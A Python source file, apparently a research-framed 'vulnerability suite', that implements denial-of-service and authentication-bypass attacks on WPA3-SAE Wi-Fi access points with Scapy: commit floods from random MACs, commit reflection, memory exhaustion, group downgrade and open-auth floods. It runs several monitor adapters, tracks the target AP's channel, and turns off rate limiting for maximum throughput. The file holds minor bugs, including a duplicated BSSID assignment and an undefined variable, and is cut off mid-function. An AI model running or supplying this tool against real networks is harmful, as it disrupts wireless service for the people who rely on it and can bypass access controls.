#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
WPA3-SAE Formal Vulnerability Suite (v2)
================================================================================
Based on: "What a Mesh: Formal Security Analysis of WPA3 SAE"
(arXiv:2603.23352v1, Metere et al., 2026)
Errata:   IEEE 802.11-24/0027r0-r2 & 0744r1 (Accepted Patches)
================================================================================
Implemented Vulnerabilities (Paper Sections & Errata):
1. commit_flood                     : §VI-B (Cookie Guzzler / Anti-Clogging Bypass)
2. reflection_attack                : §VI-A, Erratum #23 (Replay/Auth Bypass via cL=cR)
3. memory_exhaustion                : §VI-B (Known-MAC Resource Drain)
4. deadlock                         : §VI-B, Erratum #16, #17 (COMMITTED → Invalid Commit → No Del)
5. zero_scalar                      : §12.4.5.4 (Invalid Scalar=0)
6. invalid_curve                    : §12.4.5.4 (Identity Element=0)
7. downgrade                        : §12.4.8.6.4, Erratum #19 (Weak MODP Groups + MAC Logic)
8. open_auth                        : Legacy 802.11 DoS (algo=0)
9. unknown_pw_id                    : §VI-C, Erratum #1, #16 (Stall in NOTHING State)
10. simultaneous_pw_id_conflict     : §VI-C-1 (Non-termination Loop via PW-ID conflict)
11. group_mismatch_tiebreaker_deadlock : §VI-C-3, Erratum #M (MAC Tiebreaker Deadlock)
12. threshold_boundary              : §12.4.6, App.B.C (Boundary > vs >= check)
13. silent_discard                  : §12.4.8.6.3, App.B.K (Sniffing invalid commit responses)
================================================================================
"""
import os
import re
import sys
import time
import glob
import json
import socket
import random
import signal
import logging
import argparse
import subprocess
from datetime import datetime
from multiprocessing import Process, Value, Manager, Lock
from threading import Thread

from scapy.all import (
    RadioTap, Dot11, Dot11Auth, Dot11Deauth, RandMAC, sniff, sendp, conf
)

SHUTDOWN_FLAG = Value('b', False)

# ==============================================================================
# LOGGING & CONFIGURATION
# ==============================================================================
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    datefmt='%Y-%m-%dT%H:%M:%S'
)
logger = logging.getLogger("WPA3-SAE-Research")

# ==============================================================================
# SCIENTIFIC & VULNERABILITY TUNING CONSTANTS (Paper §12.4.6, §12.4.8)
# ==============================================================================
# IEEE 802.11 standard anti-clogging threshold. The AP activates defense after 
# this many new/failed authentication attempts. Keep at 5 for standard-compliant 
# DoS testing. Lowering it triggers AP protection earlier; raising it delays it.
ANTI_CLOGGING_THRESHOLD = 5

# Number of SAE-Commit frames sent per single burst. Larger values increase AP 
# RAM/CPU load but may cause driver buffer overflows or TX drops. Reduce to 64 
# for unstable/cheap Wi-Fi adapters, or increase to 256 for high-end hardware.
BURST_SIZE = 128

# Minimum time gap (seconds) between individual packets within a burst. Controls 
# raw transmission speed. Too low (<0.00005) causes hardware/driver drops; too 
# high reduces vulnerability-test efficiency. Adjust based on your adapter's TX capabilities.
INTER_PACKET_GAP = 0.0001

# Global rate limiter: maximum packets per second across all bursts. Prevents 
# adapter overheating, driver crashes, or immediate AP firmware resets. Increase 
# for stronger load, decrease if you see "No such device" or TX drop errors.
PACKETS_PER_SECOND_LIMIT = 1000000     # Effectively disabled for maximum throughput #1000

# Delay (seconds) between consecutive bursts. Lower values (e.g., 0.05-0.3) increase 
# DoS intensity and stress the AP state machine faster, but may flood console logs. 
# Higher values (1.0+) allow partial AP state recovery and keep output readable.
LOG_DELAY_BETWEEN_BURSTS = 0.05

# Delay (seconds) between starting different vulnerability processes/adapters in the
# orchestrator. Prevents simultaneous channel switches and scanner conflicts. 
# Increase if adapters fail to initialize; decrease for faster multi-IF startup.
LOG_DELAY_BETWEEN_ATTACKS = 2.0


# SAE Group IDs & Payload Lengths (Group 19-24)
SAE_GROUP_BYTES = {
    19: b'\x13\x00', 20: b'\x14\x00', 21: b'\x15\x00',
    22: b'\x16\x00', 23: b'\x17\x00', 24: b'\x18\x00'
}
SAE_GROUP_LENGTHS = {
    19: (32, 64), 20: (48, 96), 21: (66, 132),
    22: (32, 256), 23: (32, 384), 24: (32, 512)
}

# ==============================================================================
# TARGET & ENVIRONMENT CONFIG (FILL BEFORE USE)
# ==============================================================================
TARGET_BSSID_6GHZ   = ""     		       # Replace with actual 6GHz BSSID
TARGET_BSSID_5GHZ   = "AA:BB:CC:DD:EE:11"      # Replace with actual 5GHz BSSID
TARGET_BSSID_5GHZ   = "AA:BB:CC:DD:EE:12"      # Replace with actual 5GHz BSSID

# ==============================================================================
# SAE PARAMETERS - GROUP-AWARE DICTIONARIES (Groups 19-24)
# Structure: {group_id: [list of hex strings]}
# Replace INSERT placeholders with actual values from sae_extractor_arxiv_all_groups_v2.py
# or load dynamically via --sae-file sae_params.json
# ==============================================================================
# ------------------------- SAE PARAMETER (from sae_extractor_arxiv_all_groups.py) -------------------------
# --- 6 GHz Band ---
SAE_SCALARS_6GHZ = {
    19: ['INSERT_GROUP_19_SCALAR_6GHZ'],
    20: ['INSERT_GROUP_20_SCALAR_6GHZ'],
    21: ['INSERT_GROUP_21_SCALAR_6GHZ'],
    22: ['INSERT_GROUP_22_SCALAR_6GHZ'],
    23: ['INSERT_GROUP_23_SCALAR_6GHZ'],
    24: ['INSERT_GROUP_24_SCALAR_6GHZ'],
}
SAE_FINITES_6GHZ = {
    19: ['INSERT_GROUP_19_FINITE_6GHZ'],
    20: ['INSERT_GROUP_20_FINITE_6GHZ'],
    21: ['INSERT_GROUP_21_FINITE_6GHZ'],
    22: ['INSERT_GROUP_22_FINITE_6GHZ'],
    23: ['INSERT_GROUP_23_FINITE_6GHZ'],
    24: ['INSERT_GROUP_24_FINITE_6GHZ'],
}

# --- 5 GHz Band ---
SAE_SCALARS_5GHZ = {
    19: [],
    20: [],
    21: [],
    22: ['INSERT_GROUP_22_SCALAR_5GHZ'],
    23: ['INSERT_GROUP_23_SCALAR_5GHZ'],
    24: ['INSERT_GROUP_24_SCALAR_5GHZ'],
}
SAE_FINITES_5GHZ = {
    19: [],
    20: [],
    21: [],
    22: ['INSERT_GROUP_22_FINITE_5GHZ'],
    23: ['INSERT_GROUP_23_FINITE_5GHZ'],
    24: ['INSERT_GROUP_24_FINITE_5GHZ'],
}

# --- 2.4 GHz Band ---
SAE_SCALARS_2_4GHZ = {
    19: [],
    20: [],
    21: [],
    22: ['INSERT_GROUP_22_SCALAR_2_4GHZ'],
    23: ['INSERT_GROUP_23_SCALAR_2_4GHZ'],
    24: ['INSERT_GROUP_24_SCALAR_2_4GHZ'],
}
SAE_FINITES_2_4GHZ = {
    19: [],
    20: [],
    21: [],
    22: ['INSERT_GROUP_22_FINITE_2_4GHZ'],
    23: ['INSERT_GROUP_23_FINITE_2_4GHZ'],
    24: ['INSERT_GROUP_24_FINITE_2_4GHZ'],
}

# Known MACs for memory_exhaustion (Output from capture_known_macs_v2.py)
KNOWN_STA_MACS_6GHZ   = [

]
KNOWN_STA_MACS_5GHZ   = [

]
KNOWN_STA_MACS_2_4GHZ = [

]

# Scanner & Channel Config
SCANNER_INTERFACE     = "wlan0mon"         # Leave empty to disable scanner or wlan0mon
SCANNER_INTERVAL      = 2
SCANNER_DURATION      = 45                 # Duration of a single scan cycle – how long the native scanner listens per run.
MANUAL_CHANNEL_6GHZ   = "1"                 # MANUAL CHANNEL (6GHz)
MANUAL_CHANNEL_5GHZ   = ""                 # MANUAL CHANNEL (5GHz)
MANUAL_CHANNEL_2_4GHZ = ""                 # MANUAL CHANNEL (2.4GHz)

# Adapter -> Vulnerability Mapping
ADAPTER_CONFIGURATION = {
    # --- 6 GHz Band ---
#    "wlan6mon":  {"band": "6GHz", "attack": "group_mismatch_tiebreaker_deadlock"},
    # --- 5 GHz Band ---
#    "wlan4mon":  {"band": "5GHz", "attack": "group_mismatch_tiebreaker_deadlock"},
    "wlan2mon":  {"band": "5GHz", "attack": "group_mismatch_tiebreaker_deadlock"},
    # --- 2.4 GHz Band ---    
#    "wlan8mon":  {"band": "2.4GHz", "attack": "group_mismatch_tiebreaker_deadlock"},
    "wlan1mon": {"band": "2.4GHz", "attack": "group_mismatch_tiebreaker_deadlock"}         
}

# ==============================================================================
# ENCYCLOPEDIA TEXT (Printed in Help Menu)
# ==============================================================================
ENCYCLOPEDIA_TEXT = """
====================== ENCYCLOPEDIA OF VULNERABILITIES ======================

Here you will find a detailed explanation for each available vulnerability type.
Based on: "What a Mesh: Formal Security Analysis of WPA3 SAE Wireless
           Authentication" (arXiv:2603.23352v1) and Dragonblood research.

1. commit_flood (Cookie Guzzler / Omnivore) – Denial of Service
   Type: DoS
   Target: WPA3 Access Points
   Method: Rapidly sends SAE Commit frames from constantly changing,
   random Unicast MAC addresses. Each new MAC forces the AP to allocate
   a new protocol instance and memory.
   Paper-Ref: §VI-B (Memory Exhaustion / Cookie Guzzler)

2. reflection_attack (SAE-Reflection) – Authentication Bypass
   Type: Auth-Bypass
   Target: WPA3 APs with flawed SAE implementations (pre-2020)
   Method: Sends a valid SAE commit to the AP. When the AP responds with
   its own commit (cR), this payload is reflected back to the AP as peer
   commit (cL = cR).
   Standard-Fix: Erratum #23
   Paper-Ref: §VI-A, Fig. 5

3. memory_exhaustion (Known-MAC Resource Drain) – Resource DoS
   Type: DoS
   Target: WPA3 APs
   Method: Similar to commit_flood, but preferentially uses MAC addresses
   from previous incomplete SAE handshakes to bypass anti-clogging.
   Paper-Ref: §VI-B

4. deadlock (State Machine Deadlock)
   Type: State Machine Vulnerability
   Target: WPA3 APs
   Method: A valid commit transitions the protocol instance into the
   COMMITTED state. Then, an invalid commit is sent. Without a Del-event,
   the instance hangs indefinitely and blocks further auth attempts.
   Standard-Fix: Errata #16, #17
   Paper-Ref: §VI-B

5. zero_scalar (Invalid Scalar=0)
   Type: Cryptographic Weakness
   Target: Implementations failing to validate the scalar
   Method: Sends SAE commits with scalar = 0.
   Origin: Dragonblood; Validation required per §12.4.5.4

6. invalid_curve (Identity Element=0)
   Type: Information Leak
   Target: Implementations lacking curve validation
   Method: Sends commits where the element (point) is all-zero / not on curve.
   Origin: Dragonblood; Validation required per §12.4.5.4

7. downgrade (Group Downgrade)
   Type: Downgrade Vulnerability
   Target: WPA3 APs not enforcing Group 19
   Method: Instead of Group 19, proposes weak MODP groups (22, 23).
   Standard-Fix: Erratum #19
   Paper-Ref: §12.4.8.6.4, Erratum #19

8. open_auth (Legacy Open Authentication Flood)
   Type: DoS
   Target: Any 802.11 AP (WPA2/WPA3)
   Method: Floods the AP with basic Open System Authentications (algo=0).
   Origin: Generic 802.11 Vulnerability

9. unknown_pw_id (Password Identifier Stall)
   Type: Memory DoS / State Machine Stall
   Target: WPA3 APs supporting Password Identifiers
   Method: Sends SAE commits with an IEEE 802.11 Element ID Extension (33)
   Password Identifier IE containing an unknown ID.
   Standard-Fix: Errata #1, #16
   Paper-Ref: §VI-C (Password Identifier DoS)

10. simultaneous_pw_id_conflict (Password Identifier Conflict) – Non-termination Loop
    Type: State Machine Vulnerability / DoS
    Method: Continuously sends valid SAE commits alternating between two
    different Password ID IEs from the same MAC.
    Paper-Ref: §VI-C-1 (Correctness violation / Non-termination Loop)

11. group_mismatch_tiebreaker_deadlock (MAC Tiebreaker Deadlock) – Denial of Service
    Type: State Machine Deadlock
    Method: Forces the AP into the "yielder" role (Group Mismatch) using a
    spoofed, numerically larger Unicast MAC address and malformed payload.
    Standard-Fix: Erratum #M (Group Mismatch Error Handling)

12. threshold_boundary (Anti-Clogging Boundary Test) – DoS / Security Evaluation
    Type: Specification Flaw / DoS
    Method: Sends exactly as many token-less commits as the threshold (e.g., 5).
    Tests for off-by-one errors (usage of '>' vs. '>=').
    Standard-Fix: Erratum #C (Anti-Clogging Threshold operators)

13. silent_discard (Silent Discard Validation) – Error Handling Test
    Type: Information Leak Evaluation
    Method: Sends malformed commits (scalar=0) and listens whether the AP
    erroneously replies instead of silently discarding the packet.
    Standard-Fix: Erratum #K (Silent Discard on Commit Validation Failure)
"""
# ==============================================================================
# HELPER FUNCTIONS (MACs, Payloads, Channels, Sockets, Validation)
# ==============================================================================
def get_unicast_rand_mac() -> str:
    """Generates a valid Locally Administered Unicast MAC address (Bit 0 = 0, Bit 1 = 1)."""
    b = [random.randint(0x00, 0xff) for _ in range(6)]
    b[0] = (b[0] & 0xfe) | 0x02
    return ":".join(f"{x:02x}" for x in b)


def get_greater_mac(target_bssid: str) -> str:
    """Generates a Unicast MAC address numerically strictly greater than the target BSSID."""
    try:
        bssid_val = int(target_bssid.replace(':', ''), 16)
    except ValueError:
        return get_unicast_rand_mac()

    max_unicast = 0xfeffffffffff
    if bssid_val >= max_unicast:
        logger.warning(
            f"[MAC] Target BSSID {target_bssid} >= max Unicast MAC (fe:ff:ff:ff:ff:ff). "
            f"Falling back to fe:ff:ff:ff:ff:ff."
        )
        return "fe:ff:ff:ff:ff:ff"

    for _ in range(1000):
        candidate = get_unicast_rand_mac()
        if int(candidate.replace(':', ''), 16) > bssid_val:
            return candidate
    return "fe:ff:ff:ff:ff:ff"


def build_sae_payload(group_id: int, scalar: bytes, element: bytes, pw_id: str = None) -> bytes:
    """
    Builds SAE Commit payload per IEEE 802.11-2020 §12.4.5.4 & §9.4.2.248.
    Includes proper Element ID Extension (ID=255, ExtID=33) header for Password Identifier.
    """
    group_bytes = SAE_GROUP_BYTES.get(group_id, group_id.to_bytes(2, 'little'))
    payload = group_bytes + scalar + element
    if pw_id is not None:
        pw_bytes = pw_id.encode('utf-8')
        # IEEE 802.11 Password Identifier IE: Element ID 255 (0xff), Length (1 + len), Ext ID 33 (0x21)
        payload += bytes([255, len(pw_bytes) + 1, 33]) + pw_bytes
    return payload


def get_band_dicts(band: str):
    """Returns (scalars_dict, finites_dict, known_macs_list, target_bssid) for the given band."""
    if band == "6GHz":
        return SAE_SCALARS_6GHZ, SAE_FINITES_6GHZ, KNOWN_STA_MACS_6GHZ, TARGET_BSSID_6GHZ
    elif band == "5GHz":
        return SAE_SCALARS_5GHZ, SAE_FINITES_5GHZ, KNOWN_STA_MACS_5GHZ, TARGET_BSSID_5GHZ
    else:
        return SAE_SCALARS_2_4GHZ, SAE_FINITES_2_4GHZ, KNOWN_STA_MACS_2_4GHZ, TARGET_BSSID_2_4GHZ


def load_sae_file(filepath: str):
    """
    Optional JSON loader to populate SAE_SCALARS_*, SAE_FINITES_*, and KNOWN_STA_MACS_*
    from an external file (e.g. generated by sae_extractor_arxiv_all_groups_v2.py).
    """
    try:
        with open(filepath, 'r', encoding='utf-8') as f:
            data = json.load(f)
        for band_key, target_s, target_f, target_macs in [
            ("6GHz", SAE_SCALARS_6GHZ, SAE_FINITES_6GHZ, KNOWN_STA_MACS_6GHZ),
            ("5GHz", SAE_SCALARS_5GHZ, SAE_FINITES_5GHZ, KNOWN_STA_MACS_5GHZ),
            ("2.4GHz", SAE_SCALARS_2_4GHZ, SAE_FINITES_2_4GHZ, KNOWN_STA_MACS_2_4GHZ),
        ]:
            if band_key in data:
                for gid_str, s_list in data[band_key].get("scalars", {}).items():
                    if s_list:
                        target_s[int(gid_str)] = s_list
                for gid_str, f_list in data[band_key].get("finites", {}).items():
                    if f_list:
                        target_f[int(gid_str)] = f_list
                macs_from_json = data[band_key].get("known_macs", [])
                if macs_from_json:
                    target_macs.clear()
                    target_macs.extend(macs_from_json)
        logger.info(f"[CONFIG] Loaded external SAE parameters from {filepath}")
    except Exception as e:
        logger.error(f"[CONFIG] Failed to load SAE file '{filepath}': {e}")
        sys.exit(1)


def build_valid_pairs(scalars_list: list, finites_list: list, group_id: int) -> list:
    """Builds list of valid (scalar_bytes, finite_bytes) pairs for a group using zip."""
    s_len, e_len = SAE_GROUP_LENGTHS[group_id]
    pairs = []
    for s, f in zip(scalars_list, finites_list):
        s_clean = s.strip()
        f_clean = f.strip()
        if (
            "INSERT" not in s_clean and len(s_clean) == s_len * 2 and
            "INSERT" not in f_clean and len(f_clean) == e_len * 2 and
            all(c in '0123456789abcdefABCDEF' for c in s_clean + f_clean)
        ):
            try:
                pairs.append((bytes.fromhex(s_clean), bytes.fromhex(f_clean)))
            except ValueError:
                continue
    return pairs


def get_sae_pair_from_list(valid_pairs: list, group_id: int = 19):
    """Safely returns a random valid pair, falls back to random bytes if empty."""
    if not valid_pairs:
        s_len, e_len = SAE_GROUP_LENGTHS[group_id]
        return os.urandom(s_len), os.urandom(e_len)
    return random.choice(valid_pairs)


def validate_sae_data(band: str) -> bool:
    """Checks if at least one valid SAE pair exists for the target band."""
    sc, fi, _, _ = get_band_dicts(band)
    valid = []
    for gid in [19, 20, 21, 22, 23, 24]:
        if build_valid_pairs(sc.get(gid, []), fi.get(gid, []), gid):
            valid.append(gid)
    if not valid:
        logger.warning(f"[VALIDATION] {band}: No valid SAE data found. Vulnerability test will fall back to random bytes.")
        return False
    logger.info(f"[VALIDATION] {band}: Valid groups: {valid}")
    return True


def get_valid_groups(band: str) -> list:
    """Returns list of group IDs that contain valid scalar/finite pairs."""
    sc, fi, _, _ = get_band_dicts(band)
    valid = []
    for gid in [19, 20, 21, 22, 23, 24]:
        if build_valid_pairs(sc.get(gid, []), fi.get(gid, []), gid):
            valid.append(gid)
    return valid if valid else [19]


def check_interface_6ghz_support(interface: str) -> bool:
    """Checks via 'iw' whether the wireless interface supports 6 GHz frequencies (>= 5955 MHz)."""
    try:
        result = subprocess.check_output(
            ['iw', 'dev', interface, 'info'], stderr=subprocess.DEVNULL
        ).decode('utf-8')
        phy_match = re.search(r'wiphy\s+(\d+)', result)
        if phy_match:
            phy = f"phy{phy_match.group(1)}"
            channels_out = subprocess.check_output(
                ['iw', phy, 'channels'], stderr=subprocess.DEVNULL
            ).decode('utf-8')
            if re.search(r'5955(\.0)?\s+MHz', channels_out, re.IGNORECASE):
                return True
    except Exception:
        pass
    return False


def get_airodump_scan_args(include_6ghz: bool = False) -> list:
    """
    Returns '--band abg' for standard 2.4/5 GHz scans or '-C <frequencies>'
    including 6 GHz channels (1 to 233, step 4) as a frequency workaround.
    """
    if not include_6ghz:
        return ['--band', 'abg']

    freqs = []
    # 2.4 GHz
    for ch in range(1, 14):
        freqs.append(str(2407 + (5 * ch)))
    freqs.append("2484")

    # 5 GHz
    channels_5g = [
        36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112,
        116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165
    ]
    for ch in channels_5g:
        freqs.append(str(5000 + (5 * ch)))

    # 6 GHz (Channels 1 to 233, step 4)
    for ch in range(1, 234, 4):
        freqs.append(str(5955 + (5 * (ch - 1))))

    return ['-C', ",".join(freqs)]


def channel_to_freq(channel: int, band: str) -> int:
    """Converts channel number and band (2.4GHz, 5GHz, 6GHz) into MHz frequency."""
    if band == "2.4GHz":
        return 2484 if channel == 14 else 2407 + (channel * 5)
    elif band == "5GHz":
        return 5000 + (channel * 5)
    elif band == "6GHz":
        return 5935 if channel == 2 else 5950 + (channel * 5)
    raise ValueError(f"Unsupported band: {band}")


def set_channel_scientific(interface: str, channel: str, band: str = "5GHz") -> bool:
    """
    Robust channel switching supporting 2.4 GHz, 5 GHz, and 6 GHz.
    Uses frequency-based 'iw dev <iface> set freq <MHz>' first, then falls back to phy channel (2.4/5 GHz only).
    """
    subprocess.run(['ip', 'link', 'set', interface, 'up'], capture_output=True)
    time.sleep(0.1)
    try:
        ch_int = int(channel)
        freq = channel_to_freq(ch_int, band)
        res_freq = subprocess.run(
            ['iw', 'dev', interface, 'set', 'freq', str(freq)],
            capture_output=True, text=True, timeout=2
        )
        if res_freq.returncode == 0:
            time.sleep(0.2)
            return True

        # Fallback to phy channel switch for legacy drivers (2.4GHz / 5GHz only; 6GHz requires explicit frequency)
        if band != "6GHz":
            info = subprocess.run(['iw', 'dev', interface, 'info'], capture_output=True, text=True, timeout=2)
            phy_num = next(
                (line.strip().split()[1] for line in info.stdout.splitlines() if line.strip().startswith('wiphy')),
                None
            )
            if phy_num is not None:
                res_ch = subprocess.run(
                    ['iw', 'phy', f'phy{phy_num}', 'set', 'channel', str(channel)],
                    capture_output=True, timeout=2
                )
                if res_ch.returncode == 0:
                    time.sleep(0.2)
                    return True
    except Exception as e:
        logger.warning(f"[CHANNEL] Setup failed on {interface} ({band}, Ch {channel}): {e}")
    return False


def open_l2_socket(interface: str, dry_run: bool = False):
    """Opens a persistent Scapy L2socket to avoid per-burst kernel RCU synchronization stalls."""
    if dry_run:
        return None
    try:
        sock = conf.L2socket(iface=interface)
        try:
            sock.outs.settimeout(0.05)
        except Exception:
            pass
        return sock
    except Exception as e:
        logger.error(f"[SOCKET] Could not open L2socket on {interface}: {e}")
        return None


def close_l2_socket(sock):
    """Safely closes an L2socket."""
    if sock is not None:
        try:
            sock.close()
        except Exception:
            pass


def safe_send(pkt, sock, interface: str, dry_run: bool = False):
    """Sends a single packet over the persistent L2socket, re-opening on failure if needed."""
    if dry_run:
        return sock
    if sock is None:
        sock = open_l2_socket(interface, dry_run)
    if sock is not None:
        try:
            sock.send(pkt)
        except Exception:
            close_l2_socket(sock)
            sock = open_l2_socket(interface, dry_run)
    return sock


def send_burst_scientific(packet_list: list, sock, interface: str, counter: Value, dry_run: bool = False):
    """
    Paper-aligned burst sending using a persistent L2socket with timeout
    to prevent CSMA/CA freezes and kernel synchronize_net() bottlenecks.
    """
    if not packet_list or dry_run:
        return sock

    if sock is None:
        sock = open_l2_socket(interface, dry_run)
        if sock is None:
            time.sleep(1)
            return None

    start = time.time()
    batch = packet_list[:BURST_SIZE]
    sent_count = 0

    for p in batch:
        try:
            sock.send(p)
            sent_count += 1
        except (socket.timeout, BlockingIOError, TimeoutError):
            time.sleep(0.002)
        except OSError as e:
            if e.errno == 105:  # ENOBUFS
                time.sleep(0.005)
            elif e.errno in (19, 6, 100):  # ENODEV / ENXIO / ENETDOWN
                logger.error(f"[HW ERROR] {interface} lost or down ({e}). Recreating socket...")
                close_l2_socket(sock)
                time.sleep(1.0)
                sock = open_l2_socket(interface, dry_run)
                break
        except Exception as e:
            logger.warning(f"[SEND] {interface}: {e}")
            break

        if INTER_PACKET_GAP > 0:
            time.sleep(INTER_PACKET_GAP)

    elapsed = time.time() - start
    target = len(batch) / PACKETS_PER_SECOND_LIMIT
    if elapsed < target:
        time.sleep(target - elapsed)

    try:
        with counter.get_lock():
            counter.value += sent_count
    except (OSError, ValueError, RuntimeError):
        pass

    return sock


def scanner_process(iface, interval, duration, shared, lock, b5, b2, b6="", force_6ghz=False):
    """Continuous scanner loop that flushes memory regularly and tracks AP channel hops across 2.4/5/6 GHz."""
    if not iface:
        return

    wants_6ghz = bool(b6) or force_6ghz
    use_6ghz = wants_6ghz and check_interface_6ghz_support(iface)
    if wants_6ghz and not use_6ghz:
        logger.warning(f"[SCANNER] {iface} does not report 6 GHz support; falling back to 2.4/5 GHz (--band abg).")
    elif use_6ghz:
        logger.info(f"[SCANNER] 6 GHz frequency scan workaround enabled on {iface}.")

    scan_args = get_airodump_scan_args(include_6ghz=use_6ghz)

    try:
        while not SHUTDOWN_FLAG.value:
            prefix = f"/tmp/scan_cont_{int(time.time())}"
            proc = subprocess.Popen(
                ['airodump-ng', '--write', prefix, '--output-format', 'csv']
                + scan_args
                + ['--write-interval', '2', iface],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )

            scan_start = time.time()
            while time.time() - scan_start < duration:
                if SHUTDOWN_FLAG.value:
                    break
                time.sleep(3)
                csvs = glob.glob(f"{prefix}-*.csv")
                if csvs:
                    latest_csv = max(csvs, key=os.path.getctime)
                    found = parse_airodump_csv(latest_csv, b5, b2, b6)
                    with lock:
                        for b, ch in found.items():
                            if shared.get(b) != str(ch):
                                shared[b] = str(ch)
                                logger.info(f"[SCANNER] {b} AP detected on channel {ch}")

            if proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=2)
                except subprocess.TimeoutExpired:
                    proc.kill()

            for f in glob.glob(f"{prefix}*"):
                try:
                    os.remove(f)
                except Exception:
                    pass

            if SHUTDOWN_FLAG.value:
                break
            time.sleep(interval)

    except KeyboardInterrupt:
        pass
    finally:
        for f in glob.glob("/tmp/scan_cont_*"):
            try:
                os.remove(f)
            except Exception:
                pass


def parse_airodump_csv(csv_file: str, b5: str, b2: str, b6: str = "") -> dict:
    """Parses airodump-ng CSV output - separates header block from station block."""
    results = {}
    try:
        with open(csv_file, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        blocks = content.split('\n\n')
        if not blocks:
            return results
        for line in blocks[0].strip().split('\n'):
            if 'BSSID' in line or line.startswith('#') or not line.strip():
                continue
            parts = [p.strip() for p in line.split(',')]
            if len(parts) >= 14 and parts[3].lstrip('-').isdigit():
                ch = int(parts[3])
                bssid_upper = parts[0].upper()
                if b5 and bssid_upper == b5.upper() and 36 <= ch <= 177:
                    results['5GHz'] = str(ch)
                elif b2 and bssid_upper == b2.upper() and 1 <= ch <= 14:
                    results['2.4GHz'] = str(ch)
                elif b6 and bssid_upper == b6.upper() and 1 <= ch <= 233:
                    results['6GHz'] = str(ch)
    except Exception:
        pass
    return results


def _silent_discard_callback(bssid: str, results: dict, lock_obj):
    """Sniffer callback to categorize AP responses to invalid commits."""
    bssid_lower = bssid.lower()

    def cb(pkt):
        if pkt.haslayer(Dot11Auth) and pkt.addr2 and pkt.addr2.lower() == bssid_lower:
            status = pkt[Dot11Auth].status
            with lock_obj:
                if status == 0:
                    results['accepted'] += 1
                elif status in (15, 17):
                    results['rejected'] += 1
                else:
                    results['other'] += 1
    return cb


# ==============================================================================
# VULNERABILITY ENGINE (§VI-A, §VI-B, §VI-C)
# ==============================================================================
def run_attacker_process(
    interface, bssid, initial_channel, band, attack_type,
    counter, shared_channels, sae_group=None, dry_run=False, sae_filepath=None
):
    """Main vulnerability test loop inside its own process. Dynamically resolves valid groups and tracks channels."""
    if sae_filepath:
        load_sae_file(sae_filepath)

    current_channel = str(initial_channel)
    if current_channel and not set_channel_scientific(interface, current_channel, band):
        logger.warning(f"[VULN] {interface}: Channel setup warning on {band} Ch {current_channel}, continuing...")

    valid_groups = get_valid_groups(band)
    group_index = 0
    logger.info(f"[VULN] {interface} | Valid Groups: {valid_groups} | Band: {band} | Initial Ch: {current_channel}")

    scalars, finites, known_macs, _ = get_band_dicts(band)

    precomputed_pairs = {}
    for gid in valid_groups:
        pairs = build_valid_pairs(scalars.get(gid, []), finites.get(gid, []), gid)
        precomputed_pairs[gid] = pairs
        if pairs:
            preview_s = pairs[0][0][:4].hex()
            preview_f = pairs[0][1][:4].hex()
            logger.info(
                f"[PAIRS] [{interface} | {band}] Group {gid}: {len(pairs)} valid pairs loaded. "
                f"Sample: S={preview_s}... F={preview_f}..."
            )
        else:
            logger.warning(f"[PAIRS] [{interface} | {band}] Group {gid}: No valid pairs. Falling back to random bytes.")

    sock = open_l2_socket(interface, dry_run)
    burst_count = 0
    own_commit_cache = set()
    bssid_lower = bssid.lower()

    def get_sae_pair(gid: int):
        pairs = precomputed_pairs.get(gid, [])
        return get_sae_pair_from_list(pairs, gid)

    # IEEE 802.11ax (6 GHz) mandates Hash-to-Element (H2E, status=126) for SAE Commit frames
    default_sae_status = 126 if band == "6GHz" else 0

    def make_commit(
        mac: str, seq: int = 1, gid: int = 19,
        s_bytes: bytes = None, f_bytes: bytes = None,
        pw_id: str = None, status: int = None
    ):
        if s_bytes is None or f_bytes is None:
            gen_s, gen_f = get_sae_pair(gid)
            if s_bytes is None:
                s_bytes = gen_s
            if f_bytes is None:
                f_bytes = gen_f
        commit_status = default_sae_status if status is None else status
        payload = build_sae_payload(gid, s_bytes, f_bytes, pw_id)
        return (
            RadioTap() /
            Dot11(type=0, subtype=11, addr1=bssid, addr2=mac, addr3=bssid) /
            Dot11Auth(algo=3, seqnum=seq, status=commit_status) /
            payload
        )

    try:
        while True:
            if SHUTDOWN_FLAG.value:
                logger.info(f"[STOP] {interface} received shutdown signal")
                break

            latest_channel = shared_channels.get(band)
            if latest_channel and latest_channel != current_channel:
                logger.info(f"[TRACKING] {interface}: AP changed channel from {current_channel} to {latest_channel}. Hopping...")
                current_channel = latest_channel
                close_l2_socket(sock)
                set_channel_scientific(interface, current_channel, band)
                sock = open_l2_socket(interface, dry_run)

            active_group = valid_groups[group_index % len(valid_groups)]
            group_index += 1
            valid_pairs_count = len(precomputed_pairs.get(active_group, []))

            packets = []
            t0 = time.time()

            if attack_type == "commit_flood":
                # Generate unique Unicast MACs across the burst to force new AP state allocations
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group))

            elif attack_type == "reflection_attack":
                own_mac = get_unicast_rand_mac()
                s, f = get_sae_pair(active_group)
                own_commit_cache.add(own_mac.lower())
                sock = safe_send(make_commit(own_mac, gid=active_group, s_bytes=s, f_bytes=f), sock, interface, dry_run)

                def reflection_cb(pkt):
                    nonlocal sock
                    if (
                        pkt.haslayer(Dot11Auth) and
                        pkt.addr2 and pkt.addr2.lower() == bssid_lower and
                        pkt.addr1 and pkt.addr1.lower() in own_commit_cache and
                        pkt[Dot11Auth].algo == 3 and pkt[Dot11Auth].seqnum == 1
                    ):
                        # Replay the AP's own SAE Commit payload (cR) back as our Commit (cL = cR)
                        ap_payload = bytes(pkt[Dot11Auth].payload)
                        reflect_pkt = (
                            RadioTap() /
                            Dot11(type=0, subtype=11, addr1=bssid, addr2=pkt.addr1, addr3=bssid) /
                            Dot11Auth(algo=3, seqnum=1, status=0) /
                            ap_payload
                        )
                        sock = safe_send(reflect_pkt, sock, interface, dry_run)
                        own_commit_cache.discard(pkt.addr1.lower())
                        logger.info(f"[REFLECTION] Reflected AP commit back from {pkt.addr1} (cL=cR)")

                sniff(iface=interface, prn=reflection_cb, timeout=2, store=False)
                own_commit_cache.clear()
                time.sleep(0.5)

            elif attack_type == "memory_exhaustion":
                macs = (
                    random.choices(known_macs, k=ANTI_CLOGGING_THRESHOLD)
